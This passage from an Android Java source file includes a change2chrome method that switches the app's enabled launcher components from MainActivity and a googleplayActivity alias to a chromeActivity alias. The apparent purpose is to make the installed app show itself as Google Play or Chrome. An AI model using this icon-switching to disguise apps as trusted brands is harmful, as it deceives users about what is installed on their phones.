            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".googleplayActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception ex) {
            ex.printStackTrace();
        }
    }

    public void change2chrome() {
        String pkg = context.getPackageName();
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".MainActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception ex) {
            ex.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".googleplayActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception ex) {
            ex.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".chromeActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception ex) {
            ex.printStackTrace();
        }
    }
}